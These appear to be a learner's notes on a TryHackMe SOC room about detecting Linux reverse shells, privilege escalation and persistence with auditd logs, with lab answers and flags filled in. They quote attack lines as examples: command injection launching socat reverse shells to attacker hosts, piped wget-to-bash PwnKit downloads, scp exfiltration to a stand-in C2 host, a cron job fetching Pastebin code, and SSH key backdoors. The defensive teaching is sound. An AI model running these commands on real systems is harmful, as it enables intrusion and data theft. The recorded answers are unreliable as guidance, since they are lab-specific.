**Detecting Reverse Shell:** SOC typically treats reverse shells as critical alerts as they indicate that the system has already been breached and a human threat actor is actively attempting to establish a shell and continue the attack. Luckily, they are detectable with auditd. Below is the log output when a socat reverse shell is established after exploiting a vulnerability in the TryPingMe application:

Finding Reverse Shell Origin

```bash
root@thm-vm:~$ ausearch -i -x socat # Look for suspicious commands like socat
type=PROCTITLE msg=audit(09/19/25 17:42:10.903:406) : proctitle=socat TCP:10.20.20.20:2525 EXEC:'bash',[...]
type=SYSCALL msg=audit(09/19/25 17:42:10.903:406) : ppid=27806 pid=27808 auid=unset uid=serviceuser key=execroot@thm-vm:~$ ausearch -i --pid 27806 # Find its parent process and build a process tree
type=PROCTITLE msg=audit(09/19/25 17:42:07.825:404) : proctitle=/bin/sh -c 4 -W 1 127.0.0.1 && socat TCP:10.20.20.20:2525 EXEC:'bash',[...]
type=SYSCALL msg=audit(09/19/25 17:42:07.825:404) : ppid=27796 pid=27806 auid=unset uid=serviceuser key=execroot@thm-vm:~$ ausearch -i --pid 27796 # Move up the process tree to confirm its origin - TryPingMe
type=PROCTITLE msg=audit(09/19/25 17:41:57.252:403) : proctitle=/usr/bin/python3 /opt/trypingme/main.py
type=SYSCALL msg=audit(09/19/25 17:41:57.252:403) : exe=/usr/bin/python3.12 ppid=1 pid=27796 auid=unset uid=serviceuser key=exec
```

After the reverse shell to the attacker's IP is established, it is usually followed by Discovery and other stages you learned in the previous rooms. As always, you can list all commands originating from the spawned reverse shell by building a process tree:

Listing Reverse Shell Activity

```bash
root@thm-vm:~$ ausearch -i -x socat # Start from the detected reverse shell
type=PROCTITLE msg=audit(09/19/25 17:42:10.903:406) : proctitle=socat TCP:10.20.20.20:2525 EXEC:'bash',[...]
type=SYSCALL msg=audit(09/19/25 17:42:10.903:406) : ppid=27806 pid=27808 auid=unset uid=serviceuser key=execroot@thm-vm:~$ ausearch -i --ppid 27808 | grep proctitle # List all its child processes
type=PROCTITLE msg=audit(09/19/25 17:42:12.825:408) : proctitle=id
type=PROCTITLE msg=audit(09/19/25 17:42:14.371:410) : proctitle=uname -a
type=PROCTITLE msg=audit(09/19/25 17:42:25.432:412) : proctitle=ls -la .
[...]
```

**Socat (SOcket CAT)** is a powerful Linux networking utility used to create bidirectional data transfers between two data channels. It's often described as a more advanced version of netcat (nc).

In this task, use the VM to see how TryPingMe vulnerability works in practice:- Access TryPingMe through your browser or AttackBox at **http://MACHINE_IP:8000** - Access the scenario auditd logs at **ausearch -i -if /home/ubuntu/scenario/audit.log**

> Run 127.0.0.1 && whoami in the TryPingMe web app. What output do you see after the ping results? svctrypingme
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2018.png)

> Now try spawning a reverse shell to the imaginary "attacker.thm" address. Run 127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh in the web app. What is the flag returned in the TryPingMe response? THM{revshells_practitioner!}
> 

> Now look at the exported auditd logs at /home/ubuntu/scenario. Which IP spawned a similar reverse shell via the TryPingMe app? 10.14.105.255
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2019.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2020.png)

#### **17 - Privilege Escalation**

**Privilege Escalation Basics:** Another obstacle for attackers is insufficient privileges. Initial Access doesn't always mean a full system compromise, and web attacks and exploits often start as low-privilege service users. These users can sometimes be restricted to a single folder (e.g. /var/www/html) or have no ability to download and run malware. In this case, the attackers need [Privilege Escalation](https://attack.mitre.org/tactics/TA0004/), which can be achieved through various techniques. For example, to get to the root user, the threat actors may:

| **Preceding Discovery (IF)** | **Privilege Escalation (THEN)** |
| --- | --- |
| The `uname -a` shows an old, unpatched Ubuntu 16.04 | Run an exploit like PwnKit: `wget http://bad.thm/pwnkit.sh | bash` |
| The `find /bin -perm 4000` detects an `env` binary with the SUID flag | Use the SUID vulnerability to get root access: `/bin/env /bin/bash -p` |
| The `ls /etc/ssh` exposed an unprotected `ssh-backup-key` file | Try using the file to get root access: `ssh root@127.0.0.1 -i ssh-backup-key` |

**Detecting Privilege Escalation:** Detecting Privilege Escalation might be tricky because of how different it can be: There are [hundreds](https://gtfobins.github.io/#+suid) of SUID misconfigurations and thousands of software vulnerabilities, each exploitable in its own unique way. Thus, a more universal approach would be to detect the surrounding events. For example, review the attack below which has just three steps: Discovery, Privilege Escalation, and Exfiltration after the "root" access is gained.

```bash
# Detection 1: A Spike of Discovery Commands
whoami                                                # Returns "www-data" user
id; pwd; ls -la; crontab -l                           # Basic initial Discovery
ps aux | egrep "edr|splunk|elastic"                   # Security tools Discovery
uname -r                                              # Returns an old 4.4 kernel

# Detection 2: A Download to Temp Directory
wget http://c2-server.thm/pwnkit.c -O /tmp/pwnkit.c   # Pwnkit exploit download
gcc /tmp/pwnkit.c -o /tmp/pwnkit                      # Pwnkit exploit compilation
chmod +x /tmp/pwnkit                                  # Making exploit executable
/tmp/pwnkit                                           # Trying to use the exploit

# Detection 3: Data Exfiltration With SCP
whoami                                                # Now returns "root" user
tar czf dump.tar.gz /root /etc/                       # Archiving sensitive data
scp dump.tar.gz attacker@c2-server.thm:~              # Exfiltrating the data
```

Even if you don't know the exact mechanics of the [PwnKit](https://blog.qualys.com/vulnerabilities-threat-research/2022/01/25/pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec-cve-2021-4034)exploit, you can still detect anomalies using more common attack indicators. After spotting suspicious activity, you can confirm whether privilege escalation succeeded by comparing the effective user before and after the exploit. If the users differ, the attacker gained elevated privileges, like in the example below:

Looking for Reverse Shell Activity

```bash
root@thm-vm:~$ ausearch -i -x pwnkit # The PwnKit was launched by serviceuser (Look at the UID field)
type=PROCTITLE msg=audit(09/19/25 17:56:12.154:416) : proctitle=/tmp/pwnkit
type=SYSCALL msg=audit(09/19/25 17:56:12.154:416) : ppid=24302 pid=24304 auid=unset uid=serviceuser key=execroot@thm-vm:~$ ausearch -i --ppid 24304 # The PwnKit spawned a root shell (Look at the UID field)
type=PROCTITLE msg=audit(09/19/25 17:56:12.807:418) : proctitle=bash
type=SYSCALL msg=audit(09/19/25 17:56:12.807:418) : ppid=24304 pid=24310 auid=unset uid=root key=execroot@thm-vm:~$ ausearch -i --ppid 24310 # The threat actor continues the attack as root user
type=PROCTITLE msg=audit(09/19/25 17:56:15.225:424) : proctitle=whoami
type=SYSCALL msg=audit(09/19/25 17:56:15.225:424) : ppid=24310 pid=24312 auid=unset uid=root key=exec
```

Continue with the TryPingMe scenario and find out what followed the reverse shell!
You can start the hunt from ausearch -i -if /home/ubuntu/scenario/audit.log.

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2021.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2022.png)

> Which command line was used to look for the "pass" keyword in files? grep -iR pass .
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2023.png)

> Which command line was used to escalate privileges to root? su root
> 

> Looking at the detected .env file, what was the root password? nGql1pQkGa
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2024.png)

grep -iR pass /opt/trypingme/ searches for the text **"pass"** within files under the `/opt/trypingme/` directory and its subdirectories.

grep — Searches for patterns in files.
-i — Case-insensitive search, so it matches: pass, PASS, Password, PaSsWoRd
-R — Recursive search through all subdirectories.
pass — The search pattern.
/opt/trypingme/ — The directory to search.

#### **18 - Startup Persistence**

**Persistence in Linux:** Standalone Linux servers can run for years without a single reboot and are often left untouched unless something breaks. Some threat actors rely on it and do not rush to establish [Persistence](https://attack.mitre.org/tactics/TA0003/). However, those aiming for long-term access often set up one or two additional backdoors. As in Windows, there are many ways threat actors persist on Linux. Let's start with the most common ones.

**Cron Persistence:** Cron jobs are like scheduled tasks in Windows - they are the simplest way to run a process on schedule and the most popular persistence method. For example, as a part of a big espionage campaign, **APT29** deployed a fully-functional malware named GoldMax ([CrowdStrike blogpost](https://www.crowdstrike.com/en-us/blog/observations-from-the-stellarparticle-campaign/#:~:text=a%20crontab%20entry%20was%20created%20with%20a)). To ensure the malware survives a reboot, they added a new line to the victim's cron job file, located at `/var/spool/cron/<user>`.

```bash
# A line added by APT29 to /var/spool/cron/<user> to run malware on boot
@reboot nohup /home/<user>/.<hidden-directory>/<malware-name> > /dev/null 2>&1 &
```

Another example is **Rocke** cryptominer. After exploiting vulnerabilities in public-facing services like Redis or phpMyAdmin, Rocke downloads the cryptomining script from Pastebin and installs it as a `/etc/cron.d/root` cron job ([Red Canary blogpost](https://redcanary.com/blog/threat-detection/rocke-cryptominer/#:~:text=Rocke%20takes%20advantage%20of%20this%20to%20modify%20crontabs)). Note the `*/10` part, which means the script will be redownloaded every 10 minutes, likely to quickly restore its files in case the IT team accidentally deletes them.

```bash
# A simplified command that adds the cron job to /etc/cron.d/root
echo "*/10 * * * root (curl https://pastebin.com/raw/1NtRkBc3) | sh" > /etc/cron.d/root
```

**Systemd Persistence:** Systemd services host the most critical system components. Nowadays, DNS, SSH, and nearly every web service are organized as separate .service files located at `/lib/systemd/system` or `/etc/systemd/system` folders. With "root" privileges, you can make your own services, as can the threat actors. For example, the **Sandworm** group once created a "cloud-online" service to enable its GOGETTER malware to run on reboot ([Mandiant report](https://cloud.google.com/blog/topics/threat-intelligence/sandworm-disrupts-power-ukraine-operational-technology/#:~:text=When%20leveraging%20GOGETTER%2C%20Sandworm%20utilized%20a%20Systemd%20service)).

```bash
# A simplified content of /lib/systemd/system/cloud-online.service file
[Unit]
Description=Initial cloud-online job    # Fake description to mimic a trusted service
[Service]
ExecStart=/usr/bin/cloud-online         # GOGETTER malware disguisted as a trusted file
```

**Detecting Persistence:** In this room, let's focus on detecting the moment attackers establish Persistence. Both cron jobs and systemd services are defined as simple text files, which means you can monitor them for changes using auditd. In addition, Persistence can be detected by tracking the creation of related processes, specifically `crontab` for managing cron jobs and `systemctl` for managing services:

| Monitor changes in cron job files | `/etc/crontab`, `/etc/cron.d*`, `/var/spool/cron/*`, `/var/spool/crontab/*` |
| --- | --- |
| Monitor changes in systemd folders | `/lib/systemd/system/*`, `/etc/systemd/system/*`, and [less common(opens in new tab)](https://manpages.ubuntu.com/manpages/questing/en/man5/systemd.unit.5.html) locations |
| Monitor related processes such as | `nano /etc/crontab`, `crontab -e`, `systemctl start|enable <service>` |

Detecting Persistence With Auditd

```bash
root@thm-vm:~$ ausearch -i -f /etc/systemd # Look for file changes inside /etc/systemd
type=PROCTITLE msg=audit(09/22/25 16:55:12.740:806) : proctitle=vi /etc/systemd/system/malicious.service
type=PATH msg=audit(09/22/25 16:55:12.740:806) : item=1 name=/etc/systemd/system/malicious.service
type=CWD msg=audit(09/22/25 16:55:12.740:806) : cwd=/
type=SYSCALL msg=audit(09/22/25 16:55:12.740:806) : syscall=openat [...] a2=O_WRONLY|O_CREAT|O_EXCL ppid=1265 pid=1310 uid=root exe=/usr/bin/vi key=systemdroot@thm-vm:~$ ausearch -i -x crontab # Look for execution of crontab command
type=PROCTITLE msg=audit(09/22/25 17:25:14.933:807) : proctitle=crontab -e
type=SYSCALL msg=audit(09/22/25 17:25:14.933:807) : syscall=execve [...] ppid=1265 pid=1316 uid=root key=exec
```

In this task, try to detect two persistence methods by using auditd logs (**ausearch -i**). Once detected, launch the persisted malware (e.g. **/bin/malware**) and get your flag! **Note:** You might need to switch to root for this task by running **sudo su**

> What flag did you get after running the malware persisting as a service? THM{hidden_penguin!}
> 

root@thm-vm:/home/ubuntu$ ausearch -i -f /etc/systemd/ | grep proctitle (searches the Linux Audit logs for events involving the file or directory **`/etc/systemd/`**)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2025.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2026.png)

Next service: 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2027.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2028.png)

> What flag did you get after running the malware persisting as a cron job?
> 

THM{ressurect_on_reboot!}

crontab -e for editting cron jobs

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2029.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2030.png)

Check file and root then run it

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2031.png)

Checked the answer where we did find him. cat /var/spool/cron/crontabs/root 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2032.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2033.png)

#### **19 - Account Persistence**

**Account Persistence:** The previous task was mainly about making the malware survive a reboot. But what about persistent access? As an attacker, you might want to return to the victim in a month to steal more data, but don't leave any malware there. How can you maintain access without malware? It all depends on how you entered in the first place.

**New User Account:** If SSH is exposed, the attackers may create a new user account, add it to a privileged group, and then use it for further SSH logins. The detection is simple, too, as you can track the user creation events through authentication logs and then reconstruct the full process tree with auditd (by starting with `ausearch -i --ppid 27254` for the example below):

Detecting New User Account

```bash
root@thm-vm:~$ cat /var/log/auth.log | grep -E 'useradd|usermod'
2025-09-18T15:46:30 thm-vm useradd[27254]: new group: name=support, GID=1001
2025-09-18T15:46:30 thm-vm useradd[27254]: new user: name=support, UID=1001, GID=1001, home=/home/support, shell=/bin/bash
2025-09-18T15:46:32 thm-vm usermod[27258]: add 'support' to group 'sudo'
2025-09-18T15:46:32 thm-vm usermod[27258]: add 'support' to shadow group 'sudo'
```

**Backdoored SSH Keys:** Another account persistence method is to backdoor the SSH keys of one of the users and use them for future logins instead of a password. You have already encountered this in the [Linux Threat Detection 2](https://tryhackme.com/room/linuxthreatdetection2) room, where Dota3 malware added its key to the breached user. This technique is difficult for IT to spot as malicious keys can blend in with legitimate ones. For example:

Adding SSH Backdoor

```powershell
# Adding SSH backdoor to the authorized_keys
root@thm-vm:~$ echo "AAAAC3Nza...IkiINvQt/R" >> ~/.ssh/authorized_keys

# It's hard to guess which key is a backdoor!
root@thm-vm:~$ cat ~/.ssh/authorized_keys
ssh-ed25519 AAAAC3Nza...oh5fpNy1Gi # Legitimate key
ssh-ed25519 AAAAC3Nza...N9a2UYsFpQ # Legitimate key
ssh-ed25519 AAAAC3Nza...IkiINvQt/R # Backdoor key
```

By default, authorized SSH public keys are stored in each user's  `~/.ssh/authorized_keys` file, so your best detection method is to monitor changes to these files using auditd. Note that relying on process creation events is ineffective, since there are numerous ways to modify SSH keys, some of which aren't properly traced with auditd. For example, `echo [key] >> ~/.ssh/authorized_keys` will not be logged, as echo is a [shell builtin(opens in new tab)](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html):

DetectingSSHBackdoor

```powershell
# Traces of a backdoor created with "echo [key] >> ~/.ssh/authorized_keys"
# Note how the malicious "echo" command is logged simply as "bash"
root@thm-vm:~$ ausearch -i -f /.ssh/authorized_keys
type=PROCTITLE msg=audit(09/22/25 16:55:12.740:806) : proctitle=bash
type=PATH msg=audit(09/22/25 16:55:12.740:806) : item=1 name=/home/user/.ssh/authorized_keys
type=CWD msg=audit(09/22/25 16:55:12.740:806) : cwd=/
type=SYSCALL msg=audit(09/22/25 16:55:12.740:806) : syscall=openat [...] a2=O_WRONLY|O_CREAT|O_EXCL ppid=1265 pid=1310 uid=root exe=/usr/bin/vi key=systemd
```

**Application Persistence:** Imagine a WordPress website where the web admin account has been breached. With admin privileges, the attackers can add a backdoor (e.g. a [WSO web shell(opens in new tab)](https://www.wordfence.com/blog/2017/06/wso-shell/#:~:text=WSO%20is%20designed%20to%20be%20used%20via%20a%20web%20browser)) to the website and run commands through the backdoor - no cron jobs or SSH keys required! Moreover, because the persistence lives in the application layer, auditd and system logs often never see it.

While app-level persistence is beyond the scope of this room, you should be aware that it's a possible and common scenario. If you verified all possible persistence techniques, but malware somehow reappears after some time, one of your public-facing apps might be compromised!

Now, detect two more persistence methods on the VM: Backdoored user and SSH key. You can use auditd (**ausearch -i**) and authentication logs to answer the questions.

> Which user was created and added to the sudo group? koichi
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2034.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2035.png)

> Which file was changed to allow SSH key persistence? /root/.ssh/authorized_keys
> 

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2036.png)

![image.png](SOC%20L1%20-10%202%20Linux%20Threat%20Detection%201-2-3/image%2037.png)

#### **20 - Targeted Attacks and Recap**

**Targeted Attacks:** They are automated, do not care about who the victim is, and rarely employ tactics like Privilege Escalation. However, there can be more complex and more devastating attacks that target specific companies or governments. That's where you would need the learned techniques the most!

**Linux as Entry Point:** Linux machines are commonly deployed as firewalls, web servers, mail servers, or other public-facing services. Even in organizations where 99% of the infrastructure is Windows-based, a single compromised Linux server can open the door to a corporate network and result in a big [Impact](https://attack.mitre.org/tactics/TA0040/). That's why, as a SOC analyst, you need to know how to secure all popular operating systems.

**Linux in Espionage:** Linux machines can store sensitive information or be used in mission-critical networks and thus are often targeted by state-sponsored threat groups. For example, in this espionage campaign ([Symantec article](https://www.security.com/threat-intelligence/springtail-kimsuky-backdoor-espionage)), Kimsuky APT installed a backdoor on multiple important Linux targets. Interestingly, they used systemd service persistence - the technique you already know.

**Linux in Ransomware:** Linux ransomware is [on the rise](https://invenioit.com/security/linux-ransomware-attacks-rise/?srsltid=AfmBOoqCQp_0W_lZxIKX9OoiEmXNjK9ZEXx6S91fwY5bVre1o099D3wp#:~:text=EDR%20in%20Action%20%E2%86%92-,Does%20Ransomware%20Affect%20Linux%3F,-Yes%2C%20ransomware%20can), with hypervisors becoming a prime target. Imagine the case: Your company runs hundreds of Windows VMs, all sitting on just three Linux physical servers (hypervisors). If those hypervisors aren't properly secured, all corporate VMs are at risk. For a real-world example of how attackers breach hypervisors, check out the [Varonis article](https://www.varonis.com/blog/vmware-esxi-in-the-line-of-ransomware-fire#ransomware-payload).

**Threat Detection Recap:** After completing the Linux Threat Detection rooms, you should understand that Linux systems can be complex, but also critical assets to protect. Fortunately, now you can identify the risks and spot the most common techniques across the MITRE ATT&CK matrix. 

> Does Linux ransomware exist and impact organizations worldwide? Yea
> 

> Should you learn Linux threats even if working with Windows? Yes
> 

#### **21 - Conclusion -3**

Throughout a series of scenarios and real-world examples, you explored more complex, targeted Linux attacks: How adversaries overcome access constraints, how they maintain long-term persistence, and what goals they pursue. Many SOC teams skip Linux monitoring, but now you know why it's a dangerous blind spot and are prepared to detect complete attack chains in SIEM or directly on the host. We hope the auditd practice wasn't too painful, and that you enjoyed the Linux Threat Detection journey!